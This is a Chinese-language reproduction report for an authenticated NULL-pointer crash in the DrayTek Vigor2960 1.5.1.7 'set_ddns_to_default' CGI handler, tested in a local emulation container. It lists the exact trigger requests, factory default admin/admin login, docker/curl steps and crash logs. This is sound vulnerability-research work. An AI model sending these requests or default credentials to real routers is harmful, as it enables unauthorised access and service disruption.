# VULN-ddnstodefault-null-deref —— DrayTek Vigor2960 1.5.1.7 认证后 `action=set_ddns_to_default` 缺 `section` 参数触发 mainfunction.cgi SIGSEGV（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=set_ddns_to_default` 处理（handler vaddr 0x24a60 / file offset 0x1ca60）：唯一入参 `section` 经 `cgiGetValue`（0x24ab4）取回后，过共享字符过滤 0xad38（0x24ab8；NULL 输入直接返回 NULL），再与循环生成的 `ddns1`..`ddns10` 逐条 `strcmp`（0x24ae0，`strcmp@plt` 0xaa1c）
- 触发机理：请求省略 `section` → `cgiGetValue` 返回 NULL → 过滤函数对 NULL 原样返回 NULL → `strcmp("ddns1", NULL)` 空指针解引用，`mainfunction.cgi` 子进程收到 SIGSEGV
- 可观察现象（对照 → 触发）：
  - 对照：`action=set_ddns_to_default&section=w4noddns`（admin 会话）→ HTTP 200 空 body，容器 lighttpd 日志 `signal 11` 行计数不变（5 → 5）
  - 触发：`action=set_ddns_to_default&rtick=…`（admin 会话、**无** `section`）→ HTTP 200 空 body，且日志新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` 一行（5 → 6）
  - 上下文：同一触发 body 不带会话 Cookie → HTTP 200 `{"response": {"status": -10, …}}`，不崩溃（5 → 5）
  - 崩溃后 lighttpd 存活：`GET /mobile/index.html` → HTTP 200，9776 字节
- 证据（本目录）：
  - `evidence/VULN-ddnstodefault-null-deref.pcap` —— 86 帧真实 dumpcap 抓包（sha256 `98ddded997e2fe620a0baca15aca9ca2b33a0a4e71e0edc73ccbaa6ce9684db9`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-ddnstodefault-null-deref.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（`action=login`，固件出厂默认口令 `admin/admin`，仅在本地仿真环境使用；权限门 `bl 0x1e0d4` 要求 level > 3）；同一 body 无会话会被 `status -10` 拦在 handler 之前（不崩溃）
- 崩溃判据是**容器内 vendor lighttpd 日志的 `signal 11` 行增量**（`docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out`；容器名默认 `vigor2960-1517`，可用 `--container` / `VIGOR_CONTAINER` 覆盖）。计数起点非 0（同一容器里先前请求已留下记录），PoC 只用**增量**，并做前后对照
- 对照与触发、上下文三种情况的 HTTP body 都是空的（handler 只在 `strcmp` 命中 `ddns1`..`ddns10` 时才走 sink），所以差异证据是日志增量而非 HTTP 正文
- 只崩 CGI 子进程（每请求一个 fork），lighttpd 主进程存活；未做连续发包的 DoS 评估
- 崩溃点在静态上定位到 0x24ae0 的 `strcmp("ddns1", NULL)`，本次**未做 gdb 回溯**验证到指令级
- sink 分支（`ddns_cleanMyvigor.sh` / `uci set` / `ddns apply`，0x24b18..0x24b88）**未触发**：需要 `section` 恰为 `ddns1`..`ddns10`，本次有意不发
- 明确规定不覆盖：真机；WAN 侧暴露；`set_ddns_to_default` 之外的其他 action

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑 vendor lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`；本次验证实例容器名 `vigor2960-rv2`、宿主端口 18122，验证完 `docker rm -f`
- 容器 lighttpd 日志在 `/fw/tmp/log/lighttpd/lighttpd.out`（entrypoint 把 `chroot ... lighttpd -D` 的 stderr 重定向到此文件），PoC 通过本机 `docker exec` 读取
- 与真实设备的差异：qemu-user 仿真（日志前缀是 qemu 的 `qemu: uncaught target signal 11`）、无内核模块

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-ddnstodefault-null-deref.py" \
     --target http://127.0.0.1:18096 --cve VULN-ddnstodefault-null-deref \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次实际用的是 `VIGOR_CONTAINER=vigor2960-rv2`、`--target http://127.0.0.1:18122`、`--capture-port 18122`（抓包 filter `tcp port 18122`，见 `evidence/MAP.tsv`）；换端口时把 `--target`、`--capture-port` 与 `VIGOR_CONTAINER` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-ddnstodefault-null-deref.py --target http://127.0.0.1:18096`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。PoC 依赖本机 `docker exec` 读容器 lighttpd 日志作为崩溃判据；拿不到日志时 PoC 报 UNVERIFIED，不伪装成功。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-ddnstodefault-null-deref.pcap`，86 帧，22 kB，sha256 `98ddded997e2fe620a0baca15aca9ca2b33a0a4e71e0edc73ccbaa6ce9684db9`
- 本次运行 nonce：`RV-f0756fa36bec0336810899b7`（见 `MANIFEST.json`；`grep -ac` 该串在 PCAP 原始字节中出现 6 次，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18122`，started_at=`2026-12-22T03:53:42Z`，stopped_at=`2026-12-22T03:53:50Z`，tag=`rv-VULN-ddnstodefault-null-deref-1797911622-2380034`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-f0756fa36bec0336810899b7`
- `MANIFEST.json` verified_at：`2026-12-22T03:53:50Z`
- 复核：`capinfos evidence/VULN-ddnstodefault-null-deref.pcap`；`grep -a 'RV-f0756fa36bec0336810899b7' evidence/VULN-ddnstodefault-null-deref.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，5 个 POST + 1 个 GET，6 个响应全为 200）：

| 请求帧 | 请求（`POST /cgi-bin/mainfunction.cgi`，解码后 body） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=…`（46 B） | 12 | 200，text/plain |
| 22 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=…`（105 B） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR=…;path=/` |
| 36 | `action=set_ddns_to_default&section=w4noddns&rtick=…`（63 B，带会话，**对照**） | 40 | 200，空 body |
| 50 | `action=set_ddns_to_default&rtick=…`（46 B，**无**会话 Cookie，**上下文**） | 56 | 200，`{"response": {"status": -10, …}}` |
| 66 | `action=set_ddns_to_default&rtick=…`（46 B，带会话，**触发**） | 70 | 200，空 body → CGI 崩溃（日志新增 signal 11） |
| 78 | `GET /mobile/index.html`（存活检查） | 82 | 200，9776 B |

### 5.2 关键响应 / 日志

- 对照（`section=w4noddns`，带会话）：HTTP 200，body 0 字节；`signal 11` 行计数 5 → 5（无新增）
- 上下文（触发 body 不带会话）：HTTP 200，`{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`；计数 5 → 5（认证门在 handler 前拒绝）
- 触发（无 `section`，带会话）：HTTP 200，body 0 字节；计数 5 → 6，新增行为 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`，随后 lighttpd 的 `cgi died` / `process died with signal 11` 记录
- 本次运行（抓包 03:53:42Z–03:53:50Z）之后容器 lighttpd 日志第 71–74 行的相关原文（`docker exec vigor2960-rv2 cat /fw/tmp/log/lighttpd/lighttpd.out` 摘录；第 71–72 行是此前自测的触发，第 73–74 行是本次 `repro-verify.sh` 的触发）：

```
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
2026-12-22 03:53:38: (mod_cgi.c.1316) cleaning up CGI: process died with signal 11 
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
2026-12-22 03:53:49: (mod_cgi.c.1316) cleaning up CGI: process died with signal 11 
```

（计数起点 5 是同一容器里此前自测/调试请求留下的记录；本次运行新增的是第 73 行那条。判据只用增量。）
- 崩溃后 `GET /mobile/index.html` → HTTP 200，9776 字节，确认 lighttpd 主进程存活
- 三组请求的差异只在「是否带会话」与「是否给 `section`」：只有「带会话 + 无 section」新增 SIGSEGV

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200，body `admin`，带 cookie |
| 对照 | `action=set_ddns_to_default&section=w4noddns`（带会话） | 200 空 body，无新崩溃 | 200/0 B；计数 5→5 |
| 上下文 | 触发 body，无会话 Cookie | `status -10`，无崩溃 | 200，`status -10`；计数 5→5 |
| 触发 | `action=set_ddns_to_default&rtick=…`（带会话，无 `section`） | 崩溃 + 日志新增 `signal 11` | 200/0 B；计数 5→6 |
| 存活 | 触发后 `GET /mobile/index.html` | 仍服务 | 200，9776 B |

## 7. 没测 / 未成功的部分（如实边界）

- 崩溃判据是「HTTP 200 空 body + 容器 lighttpd 日志新增 `signal 11` 行」，**未做 gdb 回溯**定位到指令级；0x24ae0 的 `strcmp("ddns1", NULL)` 是 hunt 阶段的静态结论
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 容器日志已含此前调试请求的崩溃记录（计数起点 5），判据用**增量**而非绝对计数
- sink 分支（`ddns_cleanMyvigor.sh`、`uci set ddns.<n>`、`/etc/init.d/ddns apply`）未触发、未验证；也未验证能否借此造成持续性 DoS
- `evidence/VULN-ddnstodefault-null-deref.pcap` 里可见对照请求的默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真，非真实设备凭据；Cookie 值不在本报告中出现）
- hunt 阶段证据（sealed JSON、无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt4/hunt/findings/VULN-ddnstodefault-null-deref.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler `set_ddns_to_default` vaddr 0x24a60（file offset 0x1ca60）、`cgiGetValue("section")` 0x24ab4、`bl 0xad38` 0x24ab8、`bl 0xaa1c`（strcmp）0x24ae0、sink `system` 调用 0x24b18 / 0x24b50 / 0x24b80 / 0x24b88、过滤函数 0xad38、权限门 0x1e0d4
- CWE-476: NULL Pointer Dereference
- 同类先例（同一固件的其他 action 空指针崩溃）：`REPORT-VULN-login-nullptr-crash.md`、`REPORT-VULN-unknown-config-crash.md`
